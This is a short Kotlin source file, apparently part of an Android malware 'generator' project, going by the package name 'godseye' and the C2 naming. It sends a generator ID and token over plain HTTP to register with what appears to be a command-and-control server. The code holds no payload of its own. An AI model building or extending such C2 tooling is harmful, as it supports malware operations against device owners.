// language: Kotlin, file: C2Register.kt, target: Android (generator)
package com.godseye.generator

import android.os.Handler
import android.os.Looper
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

object C2Register {
    fun register(
        host: String,
        port: Int,
        scheme: String,
        genId: String,
        token: String,
        cb: ((Boolean, String) -> Unit)? = null
    ) {
        Thread {
            var ok = false
            var msg = ""
            try {
                val conn = URL("http://$host:$port/api/generator/register")
                    .openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.connectTimeout = 8_000
                conn.readTimeout = 8_000
                conn.setRequestProperty("content-type", "application/json")
                val body = JSONObject()
                    .put("gen_id", genId)
                    .put("token", token)
                    .put("scheme", scheme)
                    .toString()
                conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
                val code = conn.responseCode
                ok = code in 200..299
                msg = if (ok) "registered" else "http_$code"
            } catch (t: Throwable) {
                msg = t.message ?: "register_failed"
            }
            Handler(Looper.getMainLooper()).post { cb?.invoke(ok, msg) }
        }.start()
    }
}